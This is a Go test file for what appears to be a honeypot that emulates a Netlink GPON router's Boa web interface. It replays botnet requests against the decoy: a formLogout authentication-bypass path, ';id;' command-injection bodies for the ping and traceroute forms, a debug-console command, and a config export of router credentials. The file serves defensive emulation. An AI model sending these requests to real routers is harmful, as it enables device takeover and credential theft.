package boa

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

// TestFormsBehindLogoutBypass replays the requests a botnet sent the decoy:
// each diagnostic form and the debug console, reached through the
// formLogout login bypass, runs its command as root.
func TestFormsBehindLogoutBypass(t *testing.T) {
	const bypass = "/boaform/adminformLogout//boaform/admin/"
	for _, tt := range []struct {
		form, body, want string
		status           int
	}{
		{"formPing", "target_addr=;id;&waninf=1", "ping -c 4 ;id;", http.StatusOK},
		{"formPing6", "pingAddr=;id;&wanif=65535&go=Go&submit-url=/ping6.asp", "ping6 -c 4 ;id;", http.StatusOK},
		{"formTracert", "target_addr=;id;&waninf=1", "traceroute ;id;", http.StatusOK},
		{"formTracert6", "traceAddr=;id;&trys=1&timeout=5&datasize=38&maxhop=10&wanif=65535&go=Go", "traceroute6 ;id;", http.StatusOK},
		{"formSysCmd", "submit-url=/syscmd.asp&sysCmd=id&save=Apply&adsldbg=", "id", http.StatusFound},
	} {
		var ran []string
		run := func(method, user, cmd string) (string, string) {
			ran = append(ran, method+"|"+user+"|"+cmd)
			return "uid=0(root) gid=0(root)\n", ""
		}
		r := httptest.NewRequest(http.MethodPost, bypass+tt.form, strings.NewReader(tt.body))
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		resp := App{}.Respond(r, []byte(tt.body), run)
		if resp.Status != tt.status || len(ran) != 1 || ran[0] != "netlink-gpon-rce|root|"+tt.want {
			t.Errorf("%s = %d, ran %q, want %q", tt.form, resp.Status, ran, tt.want)
		}
		if tt.status == http.StatusOK && !strings.Contains(string(resp.Body), "uid=0(root)") {
			t.Errorf("%s body lacks the output: %s", tt.form, resp.Body)
		}
	}

	// The console returns to its page, never to another site.
	body := "submit-url=//evil.example/&sysCmd=id"
	r := httptest.NewRequest(http.MethodPost, bypass+"formSysCmd", strings.NewReader(body))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	if loc := (App{}).Respond(r, []byte(body), nil).Header.Get("Location"); loc != "/syscmd.asp" {
		t.Errorf("Location = %q", loc)
	}

	// Auth-bypass probes for login.asp and /index.htm return the login page.
	for _, target := range []string{"/boaform/adminformLogout//boaform/admin/login.asp", "/index.htm"} {
		resp := (App{}).Respond(httptest.NewRequest(http.MethodGet, target, http.NoBody), nil, nil)
		if resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), "Netlink GPON Home Gateway") {
			t.Errorf("GET %s = %d %.120q, want 200 login page", target, resp.Status, resp.Body)
		}
	}
}

func TestConfigExportBehindLogoutBypass(t *testing.T) {
	const target = "/boaform/adminformLogout//boaform/admin/formSaveConfig"
	for _, body := range []string{
		"save_cs=Backup...",
		"save_cs=Backup...&postSecurityFlag=52232",
	} {
		var recorded string
		r := httptest.NewRequest(http.MethodPost, target, strings.NewReader(body))
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		r = webapp.WithSubmissionRecorder(r, func(method, user, submitted string) {
			if method != "boa-config-export" || user != "root" {
				t.Errorf("submission = %q %q %q", method, user, submitted)
			}
			recorded = submitted
		})
		resp := (App{}).Respond(r, []byte(body), nil)
		if resp.Status != http.StatusOK || recorded != body ||
			resp.Header.Get("Content-Disposition") != `attachment; filename="config.xml"` {
			t.Fatalf("export = %d headers=%v recorded=%q", resp.Status, resp.Header, recorded)
		}
		for _, want := range []string{"SUSER_NAME", "SUSER_PASSWORD", "CWMP_ACS_PASSWORD", "WLAN_WPA_PSK", "PPPOE_PASSWORD"} {
			if !strings.Contains(string(resp.Body), `Name="`+want+`" Value="`) {
				t.Errorf("configuration missing %s: %s", want, resp.Body)
			}
		}
	}
}
